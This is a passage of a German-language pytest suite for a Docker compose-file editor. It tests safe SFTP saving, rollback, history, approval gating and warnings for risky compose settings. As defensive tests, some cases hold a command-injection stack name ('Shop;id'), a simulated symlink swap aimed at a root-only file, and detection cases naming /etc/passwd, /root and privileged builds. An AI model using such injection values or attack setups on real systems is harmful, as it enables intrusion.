    await env.store.add("h1", _stack())
    lost = pytest.importorskip("asyncssh").SFTPConnectionLost("Kanal zu")

    async def broken(path):
        raise lost

    env.sftp.lstat = broken
    done = await env.save.execute(_request(env, base=env.mod.sha256(OLD)))
    assert done.success is False and done.error == "Die Datei ließ sich nicht lesen: Kanal zu. Gespeichert wurde nichts."
    assert env.fake.files[PATH] == OLD


@pytest.mark.asyncio
async def test_a_failed_write_leaves_file_history_and_folder_clean(tmp_path):
    env = _setup(tmp_path)
    await env.store.add("h1", _stack())
    original = env.sftp._writer

    async def failing(path, mode, attrs):
        handle = await original(path, mode, attrs)

        async def write(data):
            raise PermissionError("Schreiben verweigert")

        handle.write = write
        return handle

    env.sftp._writer = failing
    done = await env.save.execute(_request(env))
    assert done.error == "Die Datei ließ sich nicht schreiben: Schreiben verweigert"
    assert env.fake.files == {PATH: OLD}
    assert env.editor.history.entries("h1", "shop") == []


@pytest.mark.asyncio
async def test_a_denied_write_is_said_plainly(tmp_path):
    from docker_stack_fakes import SftpDenied

    env = _setup(tmp_path)
    await env.store.add("h1", _stack())
    env.sftp.denied_paths.add(FOLDER)
    done = await env.save.execute(_request(env))
    assert done.error == "Die Datei ließ sich nicht schreiben: Der Benutzer, mit dem Nodvard Deck sich anmeldet, darf diese Datei nicht schreiben."
    assert issubclass(SftpDenied, PermissionError) and env.fake.files == {PATH: OLD}


def _breaking_in_place(env, *, recovery_works=True):
    """Ohne root schreibt der Editor direkt in die Datei; hier bricht das nach dem Abschneiden ab."""
    env.sftp.chown_denied = True
    original = env.sftp._writer
    calls = []

    async def writer(path, mode, attrs):
        handle = await original(path, mode, attrs)
        if path == PATH:
            calls.append(path)
            if len(calls) == 1 or not recovery_works:
                async def write(data):
                    raise ConnectionResetError("Verbindung getrennt")

                handle.write = write
        return handle

    env.sftp._writer = writer


@pytest.mark.asyncio
async def test_a_broken_in_place_write_puts_the_old_file_back(tmp_path):
    env = _setup(tmp_path)
    await env.store.add("h1", _stack())
    _breaking_in_place(env)
    done = await env.save.execute(_request(env))
    assert done.error == "Die Datei ließ sich nicht schreiben: Verbindung getrennt Die alte Fassung steht wieder auf dem Server."
    assert env.fake.files[PATH] == OLD
    assert len(env.editor.history.entries("h1", "shop")) == 1, "die alte Fassung bleibt im Verlauf, bis klar ist, was auf dem Server steht"


@pytest.mark.asyncio
async def test_if_nothing_helps_the_old_file_stays_in_the_history(tmp_path):
    env = _setup(tmp_path)
    await env.store.add("h1", _stack())
    _breaking_in_place(env, recovery_works=False)
    done = await env.save.execute(_request(env))
    assert done.error.endswith("Die Datei auf dem Server ist jetzt vielleicht unvollständig. Die alte Fassung steht im Verlauf: Lade sie "
                               "dort in den Editor und speichere sie erneut.")
    entry = env.editor.history.entries("h1", "shop")[0]
    assert env.editor.history.entry("h1", "shop", entry["id"])["content"].encode() == OLD


@pytest.mark.asyncio
async def test_a_lost_answer_after_the_rename_still_counts_as_saved(tmp_path):
    env = _setup(tmp_path)
    await env.store.add("h1", _stack())
    original = env.sftp.posix_rename

    async def renamed_but_lost(old, new):
        await original(old, new)
        raise ConnectionResetError("Antwort verloren")

    env.sftp.posix_rename = renamed_but_lost
    done = await env.save.execute(_request(env))
    assert done.success is True and env.fake.files[PATH] == NEW
    assert len(env.editor.history.entries("h1", "shop")) == 1


@pytest.mark.asyncio
async def test_a_mode_that_does_not_stick_is_mentioned(tmp_path):
    env = _setup(tmp_path)
    await env.store.add("h1", _stack())
    env.sftp.modes[PATH] = 0o100644
    original = env.sftp._writer

    async def writer(path, mode, attrs):
        handle = await original(path, mode, attrs)

        async def chmod(mode):
            return None

        handle.chmod = chmod
        return handle

    env.sftp._writer = writer
    done = await env.save.execute(_request(env))
    assert done.success is True and done.output.endswith(
        "Die Rechte der alten Datei ließen sich nicht übernehmen; die neue kann nur der Zugang von Nodvard Deck lesen.")
    assert env.sftp.modes[PATH] & 0o777 == 0o600


@pytest.mark.asyncio
async def test_saving_trims_the_history_to_twenty(tmp_path):
    env = _setup(tmp_path)
    await env.store.add("h1", _stack())
    for n in range(20):
        env.editor.history.add("h1", "shop", PATH, f"alt {n}\n".encode())
    assert (await env.save.execute(_request(env))).success is True
    entries = env.editor.history.entries("h1", "shop")
    assert len(entries) == 20 and env.editor.history.entry("h1", "shop", entries[0]["id"])["content"].encode() == OLD


@pytest.mark.asyncio
async def test_long_names_keep_the_temp_file_short(tmp_path):
    env = _setup(tmp_path)
    long_path = f"{FOLDER}/{'x' * 200}.yaml"
    env.fake.files[long_path] = OLD
    env.fake.rows = [row(config_files=long_path), *[r for r in env.fake.rows if r["project"] != "shop"]]
    await env.store.add("h1", _stack(config_files=long_path))
    from nodvard_sdk.actions import ActionRequest
    from nodvard_sdk.types import Actor

    draft = env.editor.drafts.put("h1", "shop", long_path, NEW)
    request = ActionRequest(
        action_type="docker.stack_save", host_ref="h1", proposed_by=Actor(type="user", id="u1"), reason="Test",
        payload={"project": "shop", "path": long_path, "draft": draft, "sha256": env.mod.sha256(NEW), "base_sha256": env.mod.sha256(OLD)},
    )
    assert (await env.save.execute(request)).success is True
    temp = [path for path, _ in env.sftp.seen_modes if ".nodvard-" in path]
    assert temp and all(len(path.rsplit("/", 1)[1]) <= 1 + 100 + len(".nodvard-neu-") + 12 for path in temp)


@pytest.mark.asyncio
async def test_the_file_view_says_why_a_link_is_not_edited():
    _, _, _, stacks = _mods()
    from docker_stack_fakes import FakeSftp

    sftp = FakeSftp({PATH: OLD}, {PATH: 0o120777})
    shown = await stacks.read_file(sftp, PATH)
    assert shown["content"] == OLD.decode() and shown["edit_error"].startswith("Die Datei ist ein Verweis")
    sftp = FakeSftp({PATH: b"\xff kaputt"})
    assert (await stacks.read_file(sftp, PATH))["edit_error"].startswith("Die Datei ist nicht als UTF-8")
    sftp = FakeSftp({PATH: OLD}, {PATH: 0o010644})
    assert (await stacks.read_file(sftp, PATH))["error"] == "Das ist keine normale Datei."


@pytest.mark.asyncio
async def test_one_change_per_stack_at_a_time(tmp_path):
    env = _setup(tmp_path)
    await env.store.add("h1", _stack())
    with env.save._actions.locks.hold("h1", "shop", "Anwenden"):
        error = (await env.save.execute(_request(env))).error
    assert error == "An diesem Stack läuft gerade schon etwas (Anwenden). Versuch es danach noch einmal."


# --- Echtes SFTP -----------------------------------------------------------------------------------------------------


def _real(tmp_path, real_sftp):
    fake = FakeExec()
    fake.sftp = real_sftp.sftp
    env = _setup(tmp_path / "daten", fake)
    real_sftp.file.write_bytes(OLD)
    return env


@pytest.mark.asyncio
@pytest.mark.skipif(sys.platform == "win32", reason="braucht POSIX-Rechte")
async def test_real_sftp_keeps_mode_and_leaves_nothing(tmp_path, real_sftp):
    env = _real(tmp_path, real_sftp)
    await env.store.add("h1", _stack())
    real_sftp.file.chmod(0o640)
    done = await env.save.execute(_request(env))
    assert done.success is True, done.error
    assert real_sftp.file.read_bytes() == NEW and oct(real_sftp.file.stat().st_mode & 0o777) == "0o640"
    assert sorted(p.name for p in real_sftp.file.parent.iterdir()) == ["compose.yaml"]


@pytest.mark.asyncio
@pytest.mark.skipif(sys.platform == "win32", reason="braucht POSIX-Rechte")
async def test_real_sftp_temp_file_is_private_while_written(tmp_path, real_sftp, monkeypatch):
    env = _real(tmp_path, real_sftp)
    await env.store.add("h1", _stack())
    real_sftp.file.chmod(0o644)
    seen = []
    original = env.mod._take_over_owner

    async def look(handle, old):
        tmp = next(p for p in real_sftp.file.parent.iterdir() if ".nodvard-neu-" in p.name)
        seen.append(tmp.stat().st_mode & 0o777)
        return await original(handle, old)

    monkeypatch.setattr(env.mod, "_take_over_owner", look)
    assert (await env.save.execute(_request(env))).success is True
    assert seen == [0o600] and oct(real_sftp.file.stat().st_mode & 0o777) == "0o644"


@pytest.mark.asyncio
@pytest.mark.skipif(sys.platform == "win32", reason="braucht POSIX-Rechte")
async def test_real_sftp_a_broken_in_place_write_restores_the_file(tmp_path, real_sftp, monkeypatch):
    env = _real(tmp_path, real_sftp)
    await env.store.add("h1", _stack())

    async def no_owner(handle, old):
        return False

    monkeypatch.setattr(env.mod, "_take_over_owner", no_owner)
    original = env.mod._write_in_place

    async def breaking(sftp, path, content, base):
        await original(sftp, path, b"servi", base)
        raise ConnectionResetError("Verbindung getrennt")

    monkeypatch.setattr(env.mod, "_write_in_place", breaking)
    done = await env.save.execute(_request(env))
    assert done.error.endswith("Die alte Fassung steht wieder auf dem Server.")
    assert real_sftp.file.read_bytes() == OLD


@pytest.mark.asyncio
@pytest.mark.needs_root
@pytest.mark.skipif(sys.platform == "win32" or os.geteuid() != 0, reason="Besitzer übertragen geht nur als root")
async def test_real_sftp_keeps_the_owner(tmp_path, real_sftp):
    env = _real(tmp_path, real_sftp)
    await env.store.add("h1", _stack())
    os.chown(real_sftp.file, 1234, 1234)
    original_inode = real_sftp.file.stat().st_ino
    assert (await env.save.execute(_request(env))).success is True
    stat = real_sftp.file.stat()
    assert real_sftp.file.read_bytes() == NEW
    assert stat.st_ino != original_inode
    assert (stat.st_uid, stat.st_gid) == (1234, 1234)


@pytest.mark.asyncio
@pytest.mark.skipif(sys.platform == "win32", reason="braucht Symlinks")
async def test_real_sftp_refuses_a_link_and_a_swapped_temp_file_hits_nothing(tmp_path, real_sftp, monkeypatch):
    env = _real(tmp_path, real_sftp)
    await env.store.add("h1", _stack())
    real = real_sftp.file.with_name("echt.yaml")
    real_sftp.file.rename(real)
    real_sftp.file.symlink_to("echt.yaml")
    assert (await env.save.execute(_request(env))).error.startswith("Die Datei ist ein Verweis")
    real_sftp.file.unlink()
    real.rename(real_sftp.file)

    victim = real_sftp.root / "geheim"
    victim.write_bytes(b"nur root\n")
    victim.chmod(0o600)
    original = env.mod._take_over_owner

    async def swap(handle, old):
        # Jemand mit Schreibrecht im Ordner tauscht die Temp-Datei gegen einen Verweis auf eine fremde Datei.
        tmp = next(p for p in real_sftp.file.parent.iterdir() if ".nodvard-neu-" in p.name)
        tmp.unlink()
        tmp.symlink_to(victim)
        return await original(handle, old)

    monkeypatch.setattr(env.mod, "_take_over_owner", swap)
    await env.save.execute(_request(env))
    assert victim.read_bytes() == b"nur root\n" and oct(victim.stat().st_mode & 0o777) == "0o600"


# --- Durch den echten Kern -------------------------------------------------------------------------------------------


def _url(docker_on, tail):
    return f"/api/v1/ext/docker/hosts/{docker_on.host}/stacks/shop/{tail}"


async def _adopt(client, docker_on):
    shown = {"working_dir": FOLDER, "config_files": [PATH]}
    assert (await client.post(_url(docker_on, "adopt"), json=shown, headers=docker_on.owner)).status_code == 200


def _body(docker_on, **change):
    import hashlib

    return {"path": PATH, "content": NEW.decode(), "base_sha256": hashlib.sha256(docker_on.exec.files[PATH]).hexdigest(), **change}


@pytest.mark.asyncio
async def test_check_through_the_core(client, docker_on):
    import hashlib

    await _adopt(client, docker_on)
    docker_on.exec.config = result(json.dumps(RISKY))
    checked = await client.post(_url(docker_on, "check"), json={"path": PATH, "content": NEW.decode()}, headers=docker_on.owner)
    assert checked.status_code == 200, checked.text
    assert checked.json() == {"ok": True, "error": None, "unverified": None, "warnings": RISKY_LINES, "services": ["ruhig", "web"]}
    assert docker_on.exec.stdin[-1] == NEW
    file = await client.get(_url(docker_on, "file"), headers=docker_on.owner)
    assert file.json()["files"][0]["sha256"] == hashlib.sha256(docker_on.exec.files[PATH]).hexdigest()
    assert file.json()["files"][0]["edit_error"] is None


@pytest.mark.asyncio
async def test_save_through_the_gate(client, docker_on):
    await _adopt(client, docker_on)
    old = docker_on.exec.files[PATH]
    proposed = await client.post(_url(docker_on, "save"), json=_body(docker_on), headers=docker_on.owner)
    assert proposed.status_code == 202, proposed.text
    assert (proposed.json()["status"], proposed.json()["risk"]) == ("proposed", "medium")
    assert docker_on.exec.files[PATH] == old, "vor der Freigabe ändert sich nichts"
    action = await client.get(f"/api/v1/actions/{proposed.json()['action_id']}", headers=docker_on.owner)
    assert "busybox:1.38" not in action.text and "+1 −1 Zeilen" in action.text
    approved = await client.post(f"/api/v1/actions/{proposed.json()['action_id']}/approve", headers=docker_on.owner)
    assert approved.json()["status"] == "succeeded", approved.json()
    assert docker_on.exec.files[PATH] == NEW
    entry = (await client.get(_url(docker_on, "history"), headers=docker_on.owner)).json()["entries"][0]
    assert entry["path"] == PATH
    loaded = await client.get(_url(docker_on, f"history/{entry['id']}"), headers=docker_on.owner)
    assert loaded.json()["content"].encode() == old
    assert (await client.get(_url(docker_on, "history/20990101T000000000000Z-00000000"), headers=docker_on.owner)).status_code == 404


SECRET_CONTENT = "services:\n  web:\n    image: busybox:1.38\n    command: redis-server --requirepass hunter2-geheim\n"


async def _proposal(client, docker_on, headers, *, risky):
    """Schlägt mit `headers` eine Änderung vor, die ein Passwort im Befehl trägt; `risky` macht sie zu hoch."""
    docker_on.handle.run_argv = _answering(docker_on.exec, iter([result(json.dumps(RISKY)), docker_on.exec.config])) if risky else docker_on.exec.run_argv
    sent = await client.post(_url(docker_on, "save"), json=_body(docker_on, content=SECRET_CONTENT), headers=headers)
    assert sent.status_code == 202, sent.text
    return sent.json()["action_id"], sent.json()["risk"]


@pytest.mark.asyncio
async def test_proposal_content_only_for_those_who_may_decide(client, db_session, docker_on):
    await _adopt(client, docker_on)
    operator = await login(client, db_session, "op1", "operator")
    action_id, risk = await _proposal(client, docker_on, docker_on.owner, risky=False)
    assert risk == "medium"
    url = _url(docker_on, f"save-proposals/{action_id}")
    # Medium darf der Operator freigeben, also auch ansehen.
    seen = await client.get(url, headers=operator)
    assert seen.status_code == 200, seen.text
    assert "hunter2-geheim" in seen.json()["content"] and "+    command: redis-server" in seen.json()["diff"]
    assert seen.headers["cache-control"] == "no-store"
    assert (await client.get(url, headers=docker_on.viewer)).status_code == 403
    # Der Inhalt steht für niemanden in der Aktion selbst.
    for headers in (docker_on.owner, operator):
        assert "hunter2" not in (await client.get(f"/api/v1/actions/{action_id}", headers=headers)).text


@pytest.mark.asyncio
async def test_high_proposal_is_closed_to_operators_but_open_to_the_proposer(client, db_session, docker_on):
    await _adopt(client, docker_on)
    operator = await login(client, db_session, "op1", "operator")
    action_id, risk = await _proposal(client, docker_on, docker_on.owner, risky=True)
    assert risk == "high"
    url = _url(docker_on, f"save-proposals/{action_id}")
    assert (await client.get(url, headers=operator)).status_code == 403
    assert (await client.get(url, headers=docker_on.owner)).status_code == 200
    assert "hunter2" not in (await client.get(f"/api/v1/actions/{action_id}", headers=operator)).text
    mine, mine_risk = await _proposal(client, docker_on, operator, risky=True)
    assert mine_risk == "high"
    assert (await client.get(_url(docker_on, f"save-proposals/{mine}"), headers=operator)).status_code == 200
    assert (await client.get(_url(docker_on, "save-proposals/gibt-es-nicht"), headers=operator)).status_code == 404


async def _change_action(db_session, action_id, **fields):
    from nodvard_deck.models import Action

    row = await db_session.get(Action, action_id)
    for key, value in fields.items():
        if key == "payload":
            value = {**row.payload, **value}
        setattr(row, key, value)
    await db_session.commit()


@pytest.mark.asyncio
async def test_proposal_draft_must_match_the_action(client, db_session, docker_on):
    await _adopt(client, docker_on)
    mine, _risk = await _proposal(client, docker_on, docker_on.owner, risky=False)
    other = await client.post(_url(docker_on, "save"), json=_body(docker_on, content=NEW.decode() + "# anders\n"), headers=docker_on.owner)
    from nodvard_deck.models import Action

    foreign_draft = (await db_session.get(Action, other.json()["action_id"])).payload["draft"]
    await _change_action(db_session, mine, payload={"draft": foreign_draft})
    seen = await client.get(_url(docker_on, f"save-proposals/{mine}"), headers=docker_on.owner)
    assert seen.status_code == 409, seen.text
    assert "hunter2" not in seen.text


@pytest.mark.asyncio
async def test_proposal_is_only_for_open_save_actions_of_that_stack(client, db_session, docker_on):
    await _adopt(client, docker_on)
    action_id, _risk = await _proposal(client, docker_on, docker_on.owner, risky=False)
    url = _url(docker_on, f"save-proposals/{action_id}")
    assert (await client.get(url.replace("/shop/", "/anderer/"), headers=docker_on.owner)).status_code == 404
    await _change_action(db_session, action_id, action_type="docker.registry_login")
    assert (await client.get(url, headers=docker_on.owner)).status_code == 404
    await _change_action(db_session, action_id, action_type="docker.stack_save", status="denied")
    assert (await client.get(url, headers=docker_on.owner)).status_code == 404


@pytest.mark.asyncio
@pytest.mark.parametrize("risky", [False, True])
@pytest.mark.parametrize("role", ["viewer", "operator", "admin"])
async def test_who_sees_a_proposal_matches_who_may_approve(client, db_session, docker_on, role, risky):
    await _adopt(client, docker_on)
    headers = docker_on.viewer if role == "viewer" else await login(client, db_session, f"u-{role}", role)
    action_id, _risk = await _proposal(client, docker_on, docker_on.owner, risky=risky)
    sees = (await client.get(_url(docker_on, f"save-proposals/{action_id}"), headers=headers)).status_code == 200
    may_approve = (await client.post(f"/api/v1/actions/{action_id}/approve", headers=headers)).status_code != 403
    assert sees == may_approve


@pytest.mark.asyncio
async def test_new_risky_settings_are_high_known_ones_are_not(client, docker_on, monkeypatch):
    await _adopt(client, docker_on)
    calm = docker_on.exec.config
    risky = result(json.dumps(RISKY))
    monkeypatch.setattr(docker_on.handle, "run_argv", _answering(docker_on.exec, iter([risky, calm, risky, risky])))
    proposed = await client.post(_url(docker_on, "save"), json=_body(docker_on, apply=True), headers=docker_on.owner)
    assert proposed.status_code == 202 and proposed.json()["risk"] == "high"
    action = await client.get(f"/api/v1/actions/{proposed.json()['action_id']}", headers=docker_on.owner)
    assert "Neu und riskant:" in action.text and "und den Stack anwenden" in action.text
    known = await client.post(_url(docker_on, "save"), json=_body(docker_on), headers=docker_on.owner)
    assert known.status_code == 202 and known.json()["risk"] == "medium"


@pytest.mark.asyncio
@pytest.mark.parametrize(
    ("change", "code", "detail"),
    [
        ({"base_sha256": "0" * 64}, 409, "Die Datei wurde inzwischen"),
        ({"content": None}, 409, "Die Datei ist unverändert"),
        ({"path": f"{FOLDER}/andere.yaml"}, 400, "Diese Datei gehört nicht zum Stack."),
        ({"path": f"{FOLDER}/compose.txt"}, 400, "Nur Compose-Dateien"),
        ({"extra": 1}, 422, None),
        ({"base_sha256": "kurz"}, 422, None),
    ],
)
async def test_save_errors(client, docker_on, change, code, detail):
    await _adopt(client, docker_on)
    body = _body(docker_on, **change)
    if change.get("content", "") is None:
        body["content"] = docker_on.exec.files[PATH].decode()
    refused = await client.post(_url(docker_on, "save"), json=body, headers=docker_on.owner)
    assert refused.status_code == code, refused.text
    if detail:
        assert refused.json()["detail"].startswith(detail)


@pytest.mark.asyncio
async def test_a_full_data_folder_is_a_503(client, docker_on, monkeypatch):
    await _adopt(client, docker_on)
    editor = sys.modules["nodvard_deck_ext_docker.editor"]

    def full(path, data):
        raise OSError(28, "No space left on device")

    monkeypatch.setattr(editor, "_write_private", full)
    refused = await client.post(_url(docker_on, "save"), json=_body(docker_on), headers=docker_on.owner)
    assert refused.status_code == 503
    assert refused.json()["detail"].startswith("Der Entwurf ließ sich nicht ablegen (No space left on device).")


@pytest.mark.asyncio
@pytest.mark.parametrize(
    ("answer", "code", "detail"),
    [
        (result(stderr="validating -: services.web.foo false schema\n", code=1), 422, "Compose lehnt die Datei ab: validating compose.yaml"),
        (result(code=97), 502, "Die Datei ließ sich nicht prüfen: Den Ordner des Stacks"),
    ],
)
async def test_a_draft_that_fails_the_check_is_never_proposed(client, docker_on, answer, code, detail):
    await _adopt(client, docker_on)
    docker_on.exec.config = answer
    refused = await client.post(_url(docker_on, "save"), json=_body(docker_on), headers=docker_on.owner)
    assert refused.status_code == code and refused.json()["detail"].startswith(detail)


@pytest.mark.asyncio
async def test_reading_the_current_file(client, docker_on):
    await _adopt(client, docker_on)
    docker_on.exec.modes[PATH] = 0o120777
    linked = await client.post(_url(docker_on, "save"), json=_body(docker_on), headers=docker_on.owner)
    assert linked.status_code == 409 and linked.json()["detail"].startswith("Die Datei ist ein Verweis")
    docker_on.exec.modes[PATH] = 0o100644

    async def broken(path):
        raise RuntimeError("Kanal geschlossen")

    docker_on.exec.sftp_server._reader = broken
    lost = await client.post(_url(docker_on, "save"), json=_body(docker_on), headers=docker_on.owner)
    assert lost.status_code == 502
    assert re.fullmatch(r"Datei nicht lesbar\. Fehlerkennung: [0-9a-f]{32}\.", lost.json()["detail"])
    assert "Kanal geschlossen" not in lost.text


@pytest.mark.asyncio
async def test_not_adopted_and_no_docker(client, docker_on):
    body = {"path": PATH, "content": NEW.decode()}
    refused = await client.post(_url(docker_on, "check"), json=body, headers=docker_on.owner)
    assert refused.status_code == 409 and refused.json()["detail"].startswith("Der Stack „shop“ ist nicht übernommen.")
    other = await client.post(f"/api/v1/ext/docker/hosts/{docker_on.other}/stacks/shop/check", json=body, headers=docker_on.owner)
    assert other.status_code == 404


@pytest.mark.asyncio
async def test_the_save_action_is_not_offered_on_the_server_page(client, docker_on):
    refused = await client.post(
        f"/api/v1/hosts/{docker_on.host}/actions/docker.stack_save",
        json={"payload": {"project": "shop", "path": PATH, "draft": "0" * 32}, "reason": "Test"}, headers=docker_on.owner,
    )
    assert refused.status_code == 404, refused.text


@pytest.mark.asyncio
@pytest.mark.parametrize(
    ("method", "tail", "body"),
    [("post", "check", {"path": PATH, "content": "x"}), ("post", "save", {"path": PATH, "content": "x", "base_sha256": "0" * 64}),
     ("get", "history", None), ("get", "history/20990101T000000000000Z-00000000", None)],
)
async def test_only_with_hosts_execute(client, docker_on, method, tail, body):
    kwargs = {"json": body} if body is not None else {}
    assert (await getattr(client, method)(_url(docker_on, tail), **kwargs)).status_code == 401
    assert (await getattr(client, method)(_url(docker_on, tail), headers=docker_on.viewer, **kwargs)).status_code == 403


# --- Seltene Wege --------------------------------------------------------------------------------------------------


def test_history_skips_records_that_are_not_complete(tmp_path):
    _, editor, _, _ = _mods()
    history = editor.History(tmp_path)
    good, broken, partial = (history.add("h1", "shop", PATH, OLD) for _ in range(3))
    folder = next(tmp_path.rglob(f"{good}.json")).parent
    (folder / f"{broken}.json").write_text("[1, 2]", encoding="utf-8")
    (folder / f"{partial}.json").write_text(json.dumps({"path": PATH, "saved_at": "x"}), encoding="utf-8")
    assert [e["id"] for e in history.entries("h1", "shop")] == [good]
    assert history.entry("h1", "shop", broken) is None and history.entry("h1", "shop", partial) is None


def _renames(env):
    seen = []
    original = env.sftp.posix_rename

    async def posix_rename(old, new):
        seen.append(new)
        await original(old, new)

    env.sftp.posix_rename = posix_rename
    return seen


@pytest.mark.asyncio
async def test_a_file_that_grows_while_it_is_read_is_not_edited(tmp_path):
    env = _setup(tmp_path)
    await env.store.add("h1", _stack())
    env.fake.files[PATH] = OLD + b"#" * env.mod.MAX_FILE_BYTES
    attrs = env.sftp._attrs
    env.sftp.lstat = lambda path: _async(SimpleNamespace(**{**vars(attrs(path)), "size": len(OLD)}))
    done = await env.save.execute(_request(env))
    assert done.error == f"Die Datei ist größer als {env.mod.MAX_FILE_BYTES // 1024} KB."
    assert env.editor.history.entries("h1", "shop") == []


@pytest.mark.asyncio
async def test_without_a_saved_old_version_nothing_is_written(tmp_path):
    env = _setup(tmp_path)
    await env.store.add("h1", _stack())

    def full(*args):
        raise OSError(28, "No space left on device")

    env.editor.history.add = full
    done = await env.save.execute(_request(env))
    assert done.error == "Die alte Fassung ließ sich nicht sichern, deshalb wurde nichts geändert."
    assert env.fake.files == {PATH: OLD}


@pytest.mark.asyncio
async def test_no_channel_to_the_server_is_said(tmp_path):
    from contextlib import asynccontextmanager

    env = _setup(tmp_path)
    await env.store.add("h1", _stack())

    @asynccontextmanager
    async def no_channel(host):
        raise RuntimeError("Kanal geschlossen")
        yield

    env.fake.sftp = no_channel
    done = await env.save.execute(_request(env))
    assert done.error == "Die Datei ließ sich nicht schreiben: Kanal geschlossen"
    assert env.fake.files[PATH] == OLD and env.editor.history.entries("h1", "shop") == []


@pytest.mark.asyncio
async def test_a_write_that_breaks_with_the_connection_keeps_the_old_version_in_the_history(tmp_path):
    env = _setup(tmp_path)
    await env.store.add("h1", _stack())
    writer, reader, reads = env.sftp._writer, env.sftp._reader, []

    async def failing(path, mode, attrs):
        handle = await writer(path, mode, attrs)

        async def write(data):
            raise ConnectionResetError("Verbindung getrennt")

        handle.write = write
        return handle

    async def read_once(path):
        reads.append(path)
        if len(reads) > 1:
            raise ConnectionResetError("Verbindung getrennt")
        return await reader(path)

    env.sftp._writer, env.sftp._reader = failing, read_once
    done = await env.save.execute(_request(env))
    assert done.error == f"Die Datei ließ sich nicht schreiben: Verbindung getrennt{env.mod.AFTER_FAILURE['unknown']}"
    assert len(env.editor.history.entries("h1", "shop")) == 1


@pytest.mark.asyncio
async def test_a_temp_file_that_cannot_be_created_changes_nothing(tmp_path):
    env = _setup(tmp_path)
    await env.store.add("h1", _stack())
    writer = env.sftp._writer

    async def full(path, mode, attrs):
        if ".nodvard-neu-" in path:
            raise OSError("No space left on device")
        return await writer(path, mode, attrs)

    env.sftp._writer = full
    done = await env.save.execute(_request(env))
    assert done.error == "Die Datei ließ sich nicht schreiben: No space left on device"
    assert env.fake.files == {PATH: OLD} and env.editor.history.entries("h1", "shop") == []


@pytest.mark.asyncio
async def test_a_server_without_owner_and_mode_gets_the_file_replaced_without_a_note(tmp_path):
    env = _setup(tmp_path)
    await env.store.add("h1", _stack())
    attrs = env.sftp._attrs
    env.sftp.lstat = lambda path: _async(SimpleNamespace(size=attrs(path).size, permissions=None, uid=None, gid=None))
    # Ohne root: Ein unbekannter Besitzer wird gar nicht erst übertragen, ersetzt wird trotzdem.
    env.sftp.chown_denied = True
    renamed = _renames(env)
    done = await env.save.execute(_request(env))
    assert done.success is True and done.output.endswith("Die alte Fassung steht im Verlauf.")
    assert renamed == [PATH] and env.fake.files[PATH] == NEW and _leftovers(env) == []


@pytest.mark.asyncio
async def test_an_owner_that_cannot_be_checked_means_writing_in_place(tmp_path):
    env = _setup(tmp_path)
    await env.store.add("h1", _stack())
    writer = env.sftp._writer

    async def unreadable(path, mode, attrs):
        handle = await writer(path, mode, attrs)

        async def stat():
            raise OSError("stat nicht erlaubt")

        handle.stat = stat
        return handle

    env.sftp._writer = unreadable
    renamed = _renames(env)
    done = await env.save.execute(_request(env))
    assert done.success is True and renamed == [] and env.fake.files[PATH] == NEW
    assert env.sftp.owners[PATH] == (1000, 1000) and _leftovers(env) == []


@pytest.mark.asyncio
async def test_the_dry_run_names_file_stack_changes_and_apply(tmp_path):
    env = _setup(tmp_path)
    request = _request(env, changes="+1 −1 Zeilen")
    assert (await env.save.dry_run(request)).summary == "Würde „compose.yaml“ von Stack „shop“ ersetzen (+1 −1 Zeilen)."
    request = _request(env, apply=True, changes="+1 −1 Zeilen")
    assert (await env.save.dry_run(request)).summary.endswith("ersetzen (+1 −1 Zeilen) und den Stack danach anwenden.")
    assert env.fake.files == {PATH: OLD}


@pytest.mark.asyncio
async def test_routes_refuse_bad_stack_names_and_oversized_content(client, docker_on):
    await _adopt(client, docker_on)
    bad = f"/api/v1/ext/docker/hosts/{docker_on.host}/stacks/Shop;id"
    assert (await client.post(f"{bad}/check", json={"path": PATH, "content": "x"}, headers=docker_on.owner)).status_code == 400
    assert (await client.get(f"{bad}/history", headers=docker_on.owner)).status_code == 400
    assert (await client.get(f"{bad}/history/20990101T000000000000Z-00000000", headers=docker_on.owner)).status_code == 400
    limit = sys.modules["nodvard_deck_ext_docker.editor"].MAX_FILE_BYTES
    huge = await client.post(_url(docker_on, "check"), json={"path": PATH, "content": "ä" * (limit // 2 + 1)}, headers=docker_on.owner)
    assert huge.status_code == 413 and huge.json()["detail"] == f"Die Datei ist größer als {limit // 1024} KB."


def _warn(config, **kw):
    _, editor, _, _ = _mods()
    return editor.risky_settings({"name": "shop", **config}, roots=(FOLDER,), **kw)


@pytest.mark.parametrize("name", ["daten", "fremd_v", "shopdaten"])
def test_a_custom_volume_name_does_not_claim_foreign_ownership(name):
    assert _warn({"volumes": {"db": {"name": name}}}) == [
        f"Das Volume „db“ nutzt den festen Namen „{name}“, den auch andere Stacks verwenden können.",
    ]


def test_a_custom_volume_name_keeps_the_other_volume_warnings():
    assert _warn({"volumes": {"db": {"name": "daten", "driver": "irgendwas",
                                      "driver_opts": {"type": "none", "o": "bind", "device": "/etc"}}}}) == [
        "Das Volume „db“ nutzt den festen Namen „daten“, den auch andere Stacks verwenden können.",
        "Das Volume „db“ nutzt den Treiber „irgendwas“, der auf dem Server eigene Programme ausführt.",
        "Das Volume „db“ bindet /etc vom Server ein.",
    ]


def test_a_calm_file_has_no_warnings():
    config = {
        "services": {"web": {
            "image": "x", "command": None, "entrypoint": None, "restart": "always", "ports": [{"target": 80, "published": "80"}],
            "networks": {"default": None}, "environment": {"A": "b"}, "healthcheck": {"test": ["CMD-SHELL", "true"]},
            "security_opt": ["no-new-privileges:true"], "build": {"context": FOLDER, "dockerfile": "Dockerfile"}, "x-note": 1,
            "volumes": [{"type": "bind", "source": f"{FOLDER}/daten"}, {"type": "volume", "source": "db"}],
        }},
        "networks": {"default": {"name": "shop_default", "ipam": {}}},
        "volumes": {"db": {"name": "shop_db"}},
        "x-shared": {},
    }
    assert _warn(config) == []


@pytest.mark.parametrize(
    ("config", "needle"),
    [
        ({"services": {"a": {"use_api_socket": True}}}, "use_api_socket"),
        ({"services": {"a": {"build": {"context": "/home/deck/.docker"}}}}, "/home/deck/.docker"),
        ({"services": {"a": {"build": {"context": "/root", "dockerfile": "Dockerfile"}}}}, "/root"),
        ({"services": {"a": {"build": {"context": FOLDER, "dockerfile": "/etc/passwd"}}}}, "/etc/passwd"),
        ({"services": {"a": {"build": {"context": ".", "network": "host"}}}}, "„network“"),
        ({"services": {"a": {"build": {"context": ".", "privileged": True}}}}, "„privileged“"),
        ({"services": {"a": {"build": {"context": ".", "entitlements": ["network.host"]}}}}, "„entitlements“"),
        ({"include": ["x.yaml"]}, "„include“"),
        ({"volumes": {"v": {"name": "shop_v", "driver_opts": {"type": "none", "o": "bind", "device": "/var/lib/dpkg"}}}}, "/var/lib/dpkg"),
